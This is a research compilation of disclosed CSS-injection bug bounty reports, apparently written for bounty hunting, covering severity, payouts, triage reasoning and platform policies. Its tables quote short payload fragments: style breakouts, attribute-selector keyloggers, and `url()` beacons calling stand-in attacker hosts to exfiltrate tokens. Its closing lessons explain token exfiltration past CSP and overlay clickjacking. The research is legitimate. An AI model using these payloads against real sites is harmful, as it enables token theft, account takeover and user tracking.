# B — Real CSS-injection reports: what got accepted, downgraded, paid

Collected 2026-11-08. Read-only research: HackerOne disclosed pages (browser pane + public `.json`), local corpus
`~/recon/_playbook/corpus/disclosures/` (bodies + `catalog_2026-08-21.json`), the public GitLab issue tracker API,
blogs/Medium, the Bugcrowd VRT JSON on GitHub, and program policy pages. No traffic was sent to any program asset.

## Provenance and caveats (read before citing)

- **Payout sources, in order of trust:**
  1. **page**: the H1 timeline showed the amount (e.g. "rewarded X with a $250 bounty").
  2. **json**: `bounty_amount` in the public report JSON.
  3. **catalog**: the local corpus catalog (bug-bounty-disclosures.vercel.app dump).
  4. **csv**: the `marz-hunter/Hackerone-Report` `data.csv` scrape, taken while H1 still exposed totals. Third-party, not verified on the page.
  5. **blog**: the amount the author states.

  "Hidden" means the H1 page hides the amount. "not shown" means no source gave one.
- The local corpus JSONs and today's public `.json` endpoint carry **no activity timeline**. Triage reasoning and severity changes come from rendering each H1 page in the browser pane. One report (Glassdoor #1250730) returned a Cloudflare challenge and a 404 JSON. I did not try to solve or work around it, so that row rests on a secondary source and is marked UNVERIFIED.
- Raw timeline notes: `research/raw/timelines_notes.txt`. Raw JSONs: `research/raw/*.json`.
- Triager reasoning below is paraphrased. No long quotes.

---

## Table 1 — Core CSS-injection reports (CSS is the injected primitive)

Columns: platform | program | id / URL | date (reported → disclosed) | severity (final; changes) | payout (source) | injection surface | technique | impact actually DEMONSTRATED | triage outcome + paraphrased reasoning | lesson

| # | Platform | Program | Report | Date | Severity | Payout | Surface | Technique | Demonstrated impact | Triage outcome / reasoning | Lesson |
|---|---|---|---|---|---|---|---|---|---|---|---|
| 1 | H1 | Chaturbate | [#386334](https://hackerone.com/reports/386334) | 2018-07-24 → 2018-09-19 | **High** (unchanged) | $999.99 (csv). Page: Hidden. Bounties went to 3 collaborators (nahamsec, d0nut, ziot); the csv value may be one share | URL param `bgcolor` reflected inside a `<style>` block on `/embed/` | Close the declaration with `}*{…`, then recursive stylesheet import to enumerate the CSRF token (d0nut's hosted token-stealing demo) | **CSRF token extracted live**, shown in a GIF. XSS was only floated, never shown | H1 analyst triaged in about 3 min. Program resolved the next day and paid. No downgrade | Reflection into `<style>` + a token in the DOM + a working exfil PoC = High. Real data leaving the page is the step that earns it |
| 2 | H1 | Coinbase | [#315865](https://hackerone.com/reports/315865) | 2018-02-14 → 2018-04-02 | none set | $100 (csv). Page: Hidden | Stored. The search-engine snippet says an unescaped `logo_url` was placed in a style tag (UNVERIFIED: the body is hidden) | not visible | not visible | Triaged after 2 weeks, resolved, paid. Weakness reclassified as Resource Injection | A stored CSS injection with no shown exfil was worth about $100 at a big program |
| 3 | H1 | Superhuman (Grammarly) | [#500436](https://hackerone.com/reports/500436) | 2019-02-24 → 2019-05-06 | **Medium → Low** | **$250 (page)** | DOM: `extcss` query param → `<link rel=stylesheet href=…>` built by main.js | Load an arbitrary external stylesheet | Phishing-style page restyle (screenshot). XSS only claimed for old browsers | Downgraded at triage. Paraphrase: the attacker controls only CSS, not HTML/DOM, with no code execution, so this is content spoofing / UI redress, not XSS. Reporter agreed | **Arbitrary external CSS with no data theft = Low / about $250.** Don't title it XSS |
| 4 | H1 | phpBB (OSS) | [#587727](https://hackerone.com/reports/587727) | 2019-05-22 → 2019-09-26 | **Medium** | $0 (OSS, csv 0) | BBCode tag parameter → `style=` on a span (quotes stripped, so no attribute breakout) | `position:fixed` and free placement inside the style attribute | UI redressing across the forum page (skull overlay screenshot) | Triaged the same day ("very good find"). CVE-2019-16108, fixed in 3.2.8 | OSS + stored + affects other users = Medium + CVE, but no cash. The reporter's suggested fix (digits only) was adopted in spirit |
| 5 | H1 | Slack | [#679969](https://hackerone.com/reports/679969) | 2019-08-22 → 2019-11-09 | **Low → Medium (4.3)** | $500 (csv). Page: Hidden | Sidebar custom-theme colour field (desktop/web) | `#FFF;} html{display:none}`, then the attribute-selector keylogger `input[value$=A]{background-image:url(…)}` | (a) Persistent self-DoS that survives reinstall. (b) Video of one keystroke ("A") exfiltrated. **Delivery was self-only**: the reporter admitted the theme-share button doesn't apply the payload, so the victim must paste it | Triage asked how this reaches other users without the victim pasting. The reporter conceded it doesn't. Slack still raised it to Medium 4.3 and paid | A working exfil PoC moved the needle even with weak delivery. That generosity is unusual: expect "self-inflicted" pushback |
| 6 | H1 | Chaturbate | [#745953](https://hackerone.com/reports/745953) | 2019-11-25 → 2019-12-18 | **Low** | $250 (csv). Page: Hidden | Profile bio HTML `style=` → Camo image-proxy URL rewriter | CSS escape `u\72l(` hides `url(` from the rewriter | An off-proxy request fired but **CSP blocked it**. The reporter claimed no CSRF or data leak | Staff: a real bug they will fix, but CSP protects modern browsers, so the worst case is an IP grab on old browsers | Sanitizer bypass + CSP-blocked sink = Low. Check `img-src`/`font-src` before claiming exfil |
| 7 | H1 | Acronis | [#1245165](https://hackerone.com/reports/1245165) | 2021-06-26 → 2022-11-04 | **High → Medium** | Hidden (paid the day of triage) | DOM: `color_scheme` param concatenated into `theme.<x>.css` | Client-side path traversal (`/../../`) to an open redirect (OIDC `state` param), and the stylesheet load follows the 302 to the attacker's CSS | **Video: attribute selectors on `data-test-name` leaked the logged-in username's first chars**. Customer/partner hashes sit in the same DOM. Zero-click once the link is visited | Downgraded High→Medium at triage and paid the same day. Paraphrase: the impact is comparable to reflected XSS and was paid at that rate. Reporter accepted. His earlier CSS injection (#1054406, on a page with no PII) was rated lower | **The same bug class gets graded by what is in the DOM.** CSPT + redirect is a reusable way to get "arbitrary stylesheet" |
| 8 | H1 | Expedia Group (wotif) | [#1888351](https://hackerone.com/reports/1888351) | 2023-02-27 → 2023-05-20 | **Low** (kept; mediation upheld) | $100 (local catalog). Page: Hidden | Request headers reflected and cached about 1h by a stray `info.php` (phpinfo-like). CSS via `<link>` in a header | External stylesheet used as a **visit beacon** (background image) | Victim cookies cached and readable by the next visitor (the core bug). CSS only signalled when the victim visited | The reporter re-scored it 8.8 (ATO) and asked for a re-rate. The program kept Low. H1 mediation upheld it: high complexity, needs targeted social engineering + UI, and the PoC didn't prove the cache crosses networks | CSS as decoration adds nothing to severity. Prove the core leak's reach (here, cross-network caching) |
| 9 | H1 | Nextcloud (Roundcube scope) | [#3443563](https://hackerone.com/reports/3443563) | 2025-11-27 → 2026-01-14 | **Medium 4.3** | **$0**: the program said the resource is not eligible for monetary rewards | HTML email, inline `style=` through Roundcube's style sanitizer | CSS escape `\0026quot;` decodes to an entity that closes the string token. Everything after it becomes live CSS, incl. `url()` | Victim **IP + User-Agent leaked on open** (remote-content blocking bypassed) | Triaged in 3 days, fixed in a maintenance release, marked bounty-ineligible | Webmail sanitizer bypass → tracking/IP leak = Medium on OSS. **Check the asset's reward eligibility first** |
| 10 | H1 | Nextcloud (Roundcube) | [#3590583](https://hackerone.com/reports/3590583) | 2026-03-07 → 2026-04-20 | **Medium 5.4** | $0 (ineligible) | Email `<body background="…">` copied **unquoted** into `background-image:url(VALUE)` on a container div | `data:image/png,x);background:url(//attacker/track?uid=…)`: `)` closes `url()`, and the injected CSS skips the `<style>`-block URL callback | Email-open tracking with "block remote images" ON | Triaged, fixed in Roundcube 1.6.14/1.5.14, ineligible for bounty. Reporter (nullcathedral) published a writeup | Look for sanitizer code that *builds* CSS from attributes: a second, weaker path |
| 11 | H1 | Nextcloud (Roundcube) | [#3590586](https://hackerone.com/reports/3590586) | 2026-03-07 → 2026-04-20 | **Medium 5.4** | $0 (ineligible) | Email `<style>` block | `position: fixed !important` fails an exact-match `strcasecmp('fixed')` check, then each token passes the allowlist alone | **Full-viewport phishing overlay** ("session expired, sign in again"), with screenshots in the preview pane and in a full window | Same handling as #10 | Exact-string blocklists on CSS values are bypassable with `!important`, case, comments or escapes. Overlay phishing in webmail = Medium |
| 12 | H1 | Shopify | [#601192](https://hackerone.com/reports/601192) | 2019-06-05 → 2019-07-04 | **Low** | **$0**: closed resolved without a bounty | Reflected HTML injection (`candidate=` param, `=` blocked) used to add `<style>` | `*{background:url(…)}` | Cosmetic only | Resolved, not eligible: `*.shopify.com` is reviewed case by case and HTML injection isn't an eligible type | Read the program's eligible-type list. Cosmetic CSS = $0 |
| 13 | H1 | Shopify (h1-2102 live event) | [#1087122](https://hackerone.com/reports/1087122) | 2021-01-25 → 2022-07-11 | **Medium 5.8 → 4.3 → Low 3.1 → Low 3.7** | **$900 (page: $600 + $300)** | Customer email: an RFC-valid quoted local part containing `<style>`, rendered into merchant **packing slips** | `.qty>p{font-size:0} .qty:after{content:'1337 of 1337'}` rewrites the printed quantity | Merchant reads a forged quantity and ships more goods (**physical theft**). Integrity only | H1 triage set AC:High (phishing-like, success outside attacker control) and argued UI:R. The reporter disagreed. Shopify's final CVSS was AC:H/UI:N/I:L = 3.7: integrity only, not every merchant uses packing slips, default template lacks the email. Fix: escape the email | **Pure CSS that changes a number someone acts on is business-logic impact and paid $900 at Low.** "Phishing" framing triggers AC:H |
| 14 | H1 | GitLab | [#1533976](https://hackerone.com/reports/1533976) | 2022-04-07 → 2022-09-22 | **High 7.7** | $8,690 (local catalog). Page: Hidden | Jira-integration issue title rendered as raw HTML (`v-safe-html` on an unescaped title). Later via a **fake Jira server** to remove the 255-char limit | HTML + CSS: `@import` of a **same-origin CI artifact .css** (CSP-compliant). CSS **full-page overlay links** so a click anywhere fires a form-POST script gadget. A CSS-made fake approval popup for phishing | **ATO** (sets a password on an OAuth-only account, video) and admin-user creation | Triaged, fixed in 15.0.1, CVE-2022-1940, bounty paid. Reporter added a CVSS discussion of two access paths | **CSS is the click-delivery for a state-changing gadget.** Same-origin `@import` beats `style-src 'self'`. This is the top-paid CSS-involving report in the set |
| 15 | H1 | Rocket.Chat | [#1401268](https://hackerone.com/reports/1401268) | 2021-11-16 → 2022-09-22 | **Medium 6.5 → High** (program raised it) | $0 (None) | Chat messages with the optional `marked` parser: `unescapeHTML` before marked, then DOMPurify defaults (which keep `<style>` and `style=`) | `position:fixed` overlay; `[data-username="x"] p{font-size:0} …::after{content:"hacked"}` | **Rewrites other users' messages** (content hijack) and blocks UI controls. Persistent, triggers when viewed | Raised to High at triage. CVE-2022-35251. Resolved | Impersonation/content forgery of other users in a chat app = High even with no exfil. **DOMPurify defaults allow `<style>`** |
| 16 | H1 | Rocket.Chat | [#1031613](https://hackerone.com/reports/1031613) | 2020-11-11 → 2024-08-10 | **Medium 4.3** | Hidden | `avatar` field of `sendMessage` placed in inline `style` `url()` | `none);position:fixed;inset…;z-index:999;pointer-events:none` | Full-screen overlay. Scenario: a fake 2FA prompt so users type codes into the chat box | Triaged the next day, fixed (PR 19805) | Breaking out of `url()` in an inline style gives full property control on one element, which is enough for an overlay |
| 17 | H1 | Rocket.Chat | [#1379645](https://hackerone.com/reports/1379645) | 2021-10-24 → 2024-08-10 | **Medium 4.3** | Hidden | Message `customClass` / `className` attribute | Apply the existing class `rc-popover` to hide a message so the next message renders under the previous author | **Sender impersonation** in the timeline | Triaged (payload confirmed), fixed in 4.6.0 | Class injection (reusing the app's own CSS) is CSS injection without writing CSS |
| 18 | H1 | Clario (MacKeeper) | [#783993](https://hackerone.com/reports/783993) | 2020-01-27 → 2020-05-15 | **Medium → Low (3.6)** | Hidden (a bounty was paid) | `root=` param prefixed onto an `@import url(...)` path | Host attacker CSS at the expected path | Cosmetic (background GIF) | Program downgraded the same day. H1 set 3.6 | External stylesheet with no data demo = Low |
| 19 | H1 | Glassdoor | [#1250730](https://hackerone.com/reports/1250730) | disclosed 2021-12-02 (secondary) | **Medium → Low** (secondary) | not shown | `<link>` stylesheet URL allowlist checked with "contains" | `https://attacker/x.css?http://www.glassdoor.com/` | Claimed: selectors and IE `expression()`. Shown: not verifiable | Downgraded by program (per maxwelldulin.com/Resources/697). **UNVERIFIED primary**: H1 page CF-challenged, JSON 404 | Substring allowlists on stylesheet URLs are a recurring entry point |
| 20 | H1 | Avito | [#276747](https://hackerone.com/reports/276747) | 2017-10-12 → 2019-12-12 | **Medium** | $0 (csv) | Reflected search param → attribute breakout `'><b/style=position:fixed…>` (IE11) | Inline style overlay | Visual overlay text only | Program couldn't reproduce (quote encoded). Closed Informative, then re-closed Resolved at the reporter's request | Old-browser-only CSS findings don't pay |
| 21 | H1 | Uber | [#125791](https://hackerone.com/reports/125791) | 2016-03-24 → 2016-05-09 | none set | $3,000 (json), **for the whole chain** | `theme` param → `<link href=/stylesheets/<theme>.css>` | Path traversal + open redirect → external stylesheet (the same pattern Acronis paid for 5 years later) | CSS load shown, plus a separate reflected XSS via API path traversal | Paid for the chain. Fix: allowlist theme names | `theme=`/`skin=`/`color_scheme=` params that build stylesheet paths are a stable hunting pattern |
| 22 | H1 | Elastic (Kibana) | [#858874](https://hackerone.com/reports/858874) | 2020-04-24 → 2020-07-28 | **High** | Hidden ("High severity bounty", Cloud promo) | TSVB Markdown panel **custom CSS / Less** editor | Less inline JavaScript (backtick evaluation) | Stored JS execution for other editors | Triaged in minutes, paid High | **CSS preprocessors are code.** A "custom CSS" box backed by Less/Sass-in-browser can be XSS |
| 23 | H1 | HackerOne | [#46072](https://hackerone.com/reports/46072) | 2015-02-01 → 2015-02-03 | **High** (set 2016) | **$5,000 (page)** | Markdown autolink with backslash escapes → arbitrary HTML incl. `<style>` | Restyle the report and overlay links (phishing idea). `<img onerror>` JS works in IE11 (no CSP) | IE11 JS reading `/bugs` JSON. CSS restyle and link-redirect bypass | Fixed the same day. Staff called it the platform's first XSS: a direct same-origin violation only in non-CSP clients, but their first "Severe" | The money came from **JS in a supported browser + data access**, not the CSS. CSS was the demo of control |
| 24 | GitLab tracker (H1 #1259491) | GitLab | [gitlab#337181](https://gitlab.com/gitlab-org/gitlab/-/issues/337181) | 2021-07-13 → closed 2021-10-12 | GitLab **severity::3** (≈Medium) | not shown | Markdown **Mermaid `themeCSS` directive** (meant to be scoped to the diagram) | Backslash-escaped selector characters break Mermaid's scoping parser, so the rules apply page-wide | Invisible full-viewport overlays stacked on edit/delete/confirm, so an Owner deletes the issue in 3 clicks | Accepted, fixed. Bounty not public | Scoping is a parser. Parser differentials (escapes) beat it |
| 25 | GitLab tracker (H1 #1411518) | GitLab | [gitlab#347523](https://gitlab.com/gitlab-org/gitlab/-/issues/347523) | 2021-11-29 → closed 2022-01-27 | **severity::3** | not shown | Same `themeCSS`, fix bypass with an unmatched `}` | CSP blocks `@import`, so **63,064 rules are precomputed**: case-insensitive trigram + bigram + prefix selectors on `<meta name=csrf-token content>` set custom properties, all listed in one `background-image` | **CSRF token reconstructed → CSRF as victim** (e.g. add SSH key) | Accepted as a fix-bypass. Bounty not public | **No-`@import` exfil is possible**: n-gram reconstruction in one payload. Note the separate bigram/trigram/prefix passes |
| 26 | Blog (H1, program withheld) | undisclosed | [Voorivex 2025-02-15](https://blog.voorivex.team/css-data-exfiltration-to-steal-oauth-token) | 2025 | not stated | **2 × $4,850 (blog)** | HTML injection endpoint behind DOMPurify (`<style>` allowed by default). Angle brackets filtered in the style context | OAuth `redirect_uri` to the vulnerable page. The token is reflected into a Google Ads `<script src>`. `html:has(script[src*=…])` + `background-image` + chained imports, with `:is()` nesting to fix specificity | **OAuth token theft → ATO** | Paid twice (two endpoints) | Highest clean CSS-only exfil payout found. `:has()` makes `<script src>` URLs leakable |
| 27 | Blog (H1 public program, withheld) | undisclosed | [dsonbacker, Medium 2022-10-27](https://medium.com/@dsonbacker/a-250-css-injection-my-first-finding-on-hackerone-8863ad253560) | 2022 | Low (self-rated, accepted) | **$250 (blog)** | `country` param inside `style="background-image:url(/XX.svg)"` | `);width:100vw;height:100vh;background-image:url(//attacker/img);/*` (comment eats the trailing `.svg)`) | Full-viewport image (phishing). Couldn't escape the attribute | Triaged, fixed and paid within a week | The baseline: style-attribute reflection with a cosmetic-only demo = $250. Scanners (Dalfox) missed it |
| 28 | Blog (retelling) | undisclosed (credited to RenwaX23) | [dani3l, Medium 2025-02-10](https://medium.com/@danielbelay/day-6-css-injection-clickjacking-to-account-takeover-c0a0622ac250) | 2025 | not stated | $1,150 (blog, **secondhand, UNVERIFIED**) | Community theme font input → external `custom_theme.css` served on every page incl. account settings | Quote breakout in the font value. Hide everything but the email-change submit button, relabel it with `::before` | Email change → password reset → **ATO** (as described) | not stated | CSS-only clickjacking on a same-origin page beats frame-busting |
| 29 | Research + vendor responses | Fastmail / Proton / Gmail / Outlook / Yahoo / AOL | [PortSwigger, "CSS: the bomb inside your inbox" (2026-08-06)](https://portswigger.net/research/css-the-bomb-inside-your-inbox) | 2026 | n/a | **Fastmail 2 × $1,000** (fixed). Proton disputed it, then fixed silently. Gmail not fixed when published. Outlook still working when published | Email HTML/CSS rendered in the trusted webmail UI | Sanitizer bypasses (escaped backslash, CSSOM mutation, media-query/comment tricks, `image-set()`+variables, clipboard-paste race) | Password capture via a spoofed sign-in, token theft, IP/open tracking | per vendor (as listed) | Webmail = the richest CSS-injection surface today. Vendors split on whether IP/open leaks are bugs |
| 30 | Blog | none named | [Youanes safwat, Medium 2026-05-30](https://medium.com/@YouanessZaki/css-injection-in-real-bug-bounty-engagements-a-reproducible-pattern-in-custom-profile-features-80df89377723) | 2026 | self-assigned CVSS4 8.5 | not stated | Profile "custom theme designer" → `<style>` | Prefix selectors on a CSRF token | Not evidenced: no program, outcome or payout | none | **Low evidentiary value.** It also targets `input[type=hidden]` with `background-image`, which doesn't render, so a sibling (`~`) or `:has()` pivot is needed. Don't cite as "accepted" |
| 31 | Blog | none named | [Ismayil Tahmazov, Medium 2020-08-04](https://medium.com/@tehmezovismayil/steal-input-datas-with-css-file-injection-bugbounty-449ba41a5092) | 2020 | not stated | not stated | `?css=` external stylesheet param | Iframe-driven recursive per-character exfil (server regenerates CSS each round) | Technique demo | none | Technique only. Note the iframe re-load approach when `@import` recursion isn't available |

## Table 2 — Adjacent reports that bound the class (not pure CSS injection, but triagers compare against them)

| Platform | Program | Report | Date | Sev | Payout | Why it matters for CSS injection |
|---|---|---|---|---|---|---|
| H1 | GitLab | [#1409788](https://hackerone.com/reports/1409788) | 2021-11 → 2022-05-20 | High | $8,690 (catalog) | Jupyter HTML injection. An inline-`style` transparent 100%×100% `<button>` on top of a `data-dismiss-endpoint` script gadget turns any click into a POST. CSS is the click-delivery, same as #14 |
| H1 | GitLab | [#1212822](https://hackerone.com/reports/1212822) | 2021-05 → 2021-10-18 | High | not shown | The reporter tried a Mermaid `themeCSS` exfil but **CSP blocked `@import`, so only a few characters leaked**. He pivoted to XSS. Report #25 later solved that with n-grams |
| H1 | X / Twitter | [#1392211](https://hackerone.com/reports/1392211) | 2021-11 → 2022-06-15 | Medium | $560 (json) | **Not CSS** (`<link rel=preconnect>` in ad content). A 0-click IP leak paid Medium $560, a useful comparator for CSS `url()` IP-leak claims |
| H1 | HackerOne | [#110578](https://hackerone.com/reports/110578) | 2016-01 | n/a | $500 (json) | Dangling-markup data theft (unclosed `'` attribute). The non-CSS scriptless baseline |
| H1 | HackerOne | [#199779](https://hackerone.com/reports/199779) | 2017-01 → 2017-03-26 | Low | $500 (csv) | `img-src` allowing google-analytics.com = an exfil channel past CSP. **The same reasoning applies to CSS `background:url()` (governed by img-src)** |
| H1 | Rails / IBB | [#1530898](https://hackerone.com/reports/1530898), [#1599573](https://hackerone.com/reports/1599573) | 2022 | Medium | Rails $0. **IBB $2,400 (json)** | `Rails::Html::SafeListSanitizer` with `select`+`style` allowed → `<script>` inside `<style>` survives → XSS |
| H1 | Rails / IBB | [#1656627](https://hackerone.com/reports/1656627), [#1805899](https://hackerone.com/reports/1805899) | 2022-12 → 2023-01 | Medium | Rails $0. **IBB $2,400 (json)** | Same, with `svg`+`style` / `math`+`style` (foreign-content parsing turns `<style>` raw text into markup). CVE-2022-23519 |
| H1 | IBB (Rails) | [#2931636](https://hackerone.com/reports/2931636), [#2931639](https://hackerone.com/reports/2931639), [#2931688](https://hackerone.com/reports/2931688) | 2025-01 → 2025-02-06 | Medium | not shown | ActionView `sanitize` bypass when `style` (alone or with `math`/`svg`) is allowed. **Allowing `<style>` in a sanitizer is a recurring XSS root cause, not just CSS injection** |
| H1 | GitLab | [#1665658](https://hackerone.com/reports/1665658), [#1693150](https://hackerone.com/reports/1693150) | 2022 → 2023-02-19 | High | not shown | **Label "color" field** (a classic CSS-value sink) imported from a fake GitHub server. It broke out of the attribute → stored XSS + CSP bypass. Colour fields are worth fuzzing past CSS |
| H1 | Monero | [#3679471](https://hackerone.com/reports/3679471) | 2026-04 → 2026-08-20 | Medium | None | Qt RichText HTML injection in an address-book label. `style` hides the real address (4px white text) and shows a fake "VERIFIED EXCHANGE" badge before a fund transfer. CSS-driven UI spoofing at a money-moving moment = Medium |
| H1 | Tor | [#256647](https://hackerone.com/reports/256647) | 2017 | Low | $100 (csv) | CSS `line-height` defaults fingerprint the platform. CSS as a fingerprinting side channel, Low |
| H1 | Mail.ru / Open-Xchange | #274844, #299466, #314204, #342610 | 2017-18 | n/a | $1,000 / $500 / $500 / $500 (csv) | Titles only: email `<style>` / style-filter-bypass XSS. **Bodies now 404 — UNVERIFIED details.** Shows webmail `<style>` handling was paying in 2017-18 too |

---

## Step 3 — Platform and program stance

### Bugcrowd VRT ([vulnerability-rating-taxonomy.json](https://github.com/bugcrowd/vulnerability-rating-taxonomy), release 2026-07-08)
- **No "CSS injection" entry exists.** No node name contains "css" or "style".
- The nearest buckets are under *Server-Side Injection > Content Spoofing*:
  - **HTML Content Injection = P5**
  - Text Injection = P5
  - Email HTML Injection = P4
  - **iframe Injection = P3**
  - External Authentication Injection = P4
- Clickjacking:
  - Sensitive Click-Based Action = P4
  - Non-Sensitive Action / Form Input = P5
- XSS:
  - IE-Only = P5 (where old `expression()` claims land)
  - Stored Non-Privileged→Anyone = P2
  - Reflected Non-Self = P3
- AI Application Security > Markdown/HTML Injection = P4.
- **Implication:** on Bugcrowd, a CSS injection with no other impact defaults to P5 Content Spoofing. To leave P5 it must be re-filed under the impact it achieves: data exposure, CSRF, clickjacking a sensitive action, or XSS.

### Intigriti triage standards ([kb.intigriti.com/…/10335710](https://kb.intigriti.com/en/articles/10335710-intigriti-triage-standards), §6.2)
- Content, HTML and CSS injection default to **low** unless critical confidential data can be stolen. Their example is dangling markup.

### Google VRP ([Limited content reflection or content spoofing](https://bughunters.google.com/learn/invalid-reports/invalid-attack-scenarios/5748155129528320/limited-content-reflection-or-content-spoofing))
- Reflected text or a safe HTML subset that can't reach XSS is not a vulnerability by itself.
- Phishing/social-engineering framing rarely meets the bar. It needs an extremely convincing multi-bug chain.

### Program exclusion wording (verified on the live page unless noted)
1. **FIS (Bugcrowd)**, [bugcrowd.com/engagements/fis](https://bugcrowd.com/engagements/fis): the out-of-scope list includes content spoofing / text injection, with HTML or CSS injection named as examples. **Flat exclusion.** The same list also excludes reflected/DOM XSS and CSRF.
2. **Patchstack**, [bug-bounty-guidelines-rules](https://patchstack.com/articles/bug-bounty-guidelines-rules/): "CSS injection" is listed as out of scope **with no exception**. HTML-only injection without JS execution is also rejected.
3. **ReadMe**, [docs.readme.com bug bounty](https://docs.readme.com/main/docs/bug-bounty-program): content spoofing / text injection is out of scope **unless** there is an attack vector or the ability to modify HTML/CSS. **Here, HTML/CSS control is the bar to clear, not the exclusion.**
4. **HackenProof** (platform default), [out-of-scope-bugs](https://docs.hackenproof.com/bug-bounty/vulnerability-classification/web-and-mobile/out-of-scope-bugs): text injection is out of scope when there is no control over HTML/CSS and no attack vector.
5. **Shopify** (decision in [#601192](https://hackerone.com/reports/601192)): `*.shopify.com` is case by case, and HTML injection is not an eligible type, so a CSS-via-HTML-injection report was resolved with no bounty.
6. Also seen in search snippets, not opened (UNVERIFIED): SentinelOne, Vultr, CS Money and CDN77 use the same "without an attack vector or the ability to modify HTML/CSS" template.

**Read the template carefully.** The common "content spoofing / text injection" exclusion often *carves out* HTML/CSS control. Arbitrary CSS can therefore be in scope on those programs. It is still graded by impact, and a flat-exclusion program (FIS, Patchstack) will close it regardless.

---

## Analysis — what separated Medium/High from Low/$0 (only data seen above)

### Severity distribution (Table 1 rows 1-23, H1 reports with a visible rating)
- **High (5):**
  - Chaturbate #386334 (CSRF token exfil)
  - GitLab #1533976 (ATO via overlay-delivered POST)
  - Rocket.Chat #1401268 (rewrites other users' messages)
  - Kibana #858874 (Less → JS)
  - HackerOne #46072 (IE11 JS + data)
- **Medium (9):** phpBB, Slack, Acronis, 3× Roundcube, 2× Rocket.Chat (avatar overlay, class impersonation), Avito.
- **Low (7):** Grammarly, Chaturbate Camo, Expedia, Shopify ×2, Clario, Glassdoor*.
- **Moved down (5):** Grammarly M→L, Acronis H→M, Shopify packing slip M→L, Clario M→L, Glassdoor M→L*. **Moved up (2):** Slack L→M, Rocket.Chat M→H. Mediation upheld Low: Expedia.

### What earned Medium/High
1. **Secret leaves the page via a working PoC.**
   - CSRF token: Chaturbate High; GitLab themeCSS accepted at severity::3 and chained to CSRF.
   - Username/PII from the DOM: Acronis, graded Medium and "paid like reflected XSS".
   - OAuth token: Voorivex, 2×$4,850.
   - Slack got Medium on a single exfiltrated keystroke even with self-only delivery.
   - The deciding factor each time was demonstrated extraction, not a theoretical selector list.
2. **CSS as the click-delivery for a state-changing gadget.** GitLab #1533976 (High, $8,690) and #1409788 (High, $8,690): full-viewport transparent overlays turn any click into a POST → ATO / admin creation. dani3l's retelling ($1,150): hide everything but the email-change button.
3. **Forging what another user sees in a trust-critical UI.**
   - Rocket.Chat: rewriting other users' messages → High; sender impersonation → Medium.
   - Roundcube: full-viewport phishing overlay → Medium.
   - Monero: fake verified badge before a transfer → Medium.
   - Shopify: forged packing-slip quantity → paid $900 but rated Low (AC:H).
4. **Sanitizer/parser bypass in shared OSS** (phpBB, Roundcube ×3, Mermaid scoping ×2) reliably gets Medium + CVE/advisory. The cash depends on scope: Nextcloud's Roundcube asset paid $0, phpBB $0, Rocket.Chat $0.

### What stayed Low / Informative / $0
- **Arbitrary external stylesheet with only a restyle or phishing screenshot:** Grammarly ($250, explicitly downgraded as "content spoofing, not XSS"), Clario (Low), Glassdoor (Low*), dsonbacker ($250), Shopify interviewing ($0, ineligible type).
- **Exfil sink blocked by CSP:** Chaturbate Camo (Low; staff said CSP protects modern browsers).
- **CSS used as decoration on a different core bug:** Expedia stayed Low; mediation said complexity and social engineering weren't offset.
- **Old-browser-only vectors** (IE `expression()`, IE11 attribute tricks): Avito $0. The VRT puts IE-only XSS at P5.
- **Triagers pushed back on these arguments:**
  - "Phishing" framing triggers Attack Complexity: High (Shopify #1087122).
  - "Victim must paste/apply it" triggers a self-inflicted challenge (Slack, though it was still accepted).

### Payout band (CSS-centred rows with any visible amount)
- **Typical: $100-$500.** Coinbase $100, Expedia $100, Grammarly $250, Chaturbate Camo $250, dsonbacker $250, Slack $500.
- **Mid: $900-$1,150.** Chaturbate token exfil $999.99 (csv, possibly one collaborator's share), Shopify packing slip $900, Fastmail 2×$1,000, dani3l $1,150 (secondhand).
- **Top: $4,850-$8,690.** Only when CSS completes a chain to ATO or credential/token theft: Voorivex 2×$4,850, GitLab #1533976 $8,690 (HTML+CSS).
- **Outliers outside the CSS-only band:**
  - HackerOne $5,000 (2015) was for IE11 JS + data access.
  - Uber $3,000 was a chain incl. reflected XSS.
- **$0 is common** on OSS/VDP-style or ineligible assets, even at Medium/High: phpBB, Roundcube ×3, Rocket.Chat High, Avito, Shopify interviewing.

### Lessons for hunters
1. **Demonstrate the leak, end to end.** The token, PII or keystroke must reach your server, on a video. That is the single strongest predictor of Medium+.
2. **Pick pages where the DOM holds something.** Acronis said this outright: the same injection on a page without PII was rated lower. Before reporting, inventory what is in the DOM: `<meta name=csrf-token>`, hidden inputs, `data-*` attributes, script `src` query strings, which are leakable with `:has()`.
3. **Check the CSP sinks before claiming exfil.**
   - `img-src` governs `background:url()`; `font-src` governs `@font-face`; `style-src` governs `@import`.
   - When `@import` is blocked, ship precomputed n-gram rules (GitLab #1411518).
   - When `style-src 'self'` holds, look for a same-origin file to import (GitLab CI artifacts, #1533976).
4. **Frame overlays as clickjacking of a sensitive action, never as "phishing".** "Phishing" pulls AC:High / P5. "Victim clicks anywhere → server-side state change" maps to VRT Clickjacking-Sensitive (P4) or CSRF-equivalent, and paid High at GitLab.
5. **Map the reachable sink as well as the injection.** Recurring entry points:
   - theme/skin/colour params building stylesheet paths (Uber 2016 → Acronis 2021), often with CSPT + open redirect to reach an external file
   - `extcss`-style params, colour pickers, custom-theme fields, BBCode/markdown style attributes
   - Mermaid `themeCSS`, Less/Sass "custom CSS" boxes (can be JS)
   - DOMPurify default configs (keep `<style>`)
   - webmail sanitizers: escapes, `!important`, unquoted `url()` built from attributes
6. **Read the eligibility clause, not just the exclusion list.** Flat bans (FIS, Patchstack) will close it. Conditional clauses (ReadMe, HackenProof) treat HTML/CSS control as the price of entry. Intigriti's default is Low unless critical confidential data is stolen.
